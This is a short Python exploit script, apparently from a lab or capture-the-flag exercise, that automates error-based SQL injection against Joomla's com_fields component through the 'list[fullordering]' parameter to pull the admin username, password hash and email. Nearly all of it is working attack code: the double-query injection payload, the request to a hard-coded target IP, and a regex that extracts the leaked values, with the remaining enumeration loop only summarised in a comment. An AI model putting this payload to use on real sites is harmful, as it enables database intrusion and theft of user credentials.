# What it does: automate error-based SQL injection to extract Joomla users.
# Why here: dump the admin username, bcrypt hash and email from the Joomla database.
import requests
import re

TARGET = "10.130.177.13"
BASE_URL = f"http://{TARGET}/index.php"
BASE_PARAMS = {"option": "com_fields", "view": "fields", "layout": "modal"}

def to_hex(s):
    return "0x" + s.encode().hex()

def query(sql):
    payload = (
        f"(SELECT 1 FROM(SELECT COUNT(*),CONCAT("
        f"0x7171767071,"
        f"({sql}),"
        f"0x716a707671,"
        f"FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.CHARACTER_SETS GROUP BY x)a)"
    )
    params = {**BASE_PARAMS, "list[fullordering]": payload}
    r = requests.get(BASE_URL, params=params)
    match = re.search(r"qqvpq(.*)qjpvq", r.text)
    if match:
        return match.group(1)
    return None

# ... (full script iterates databases, tables, and user rows)
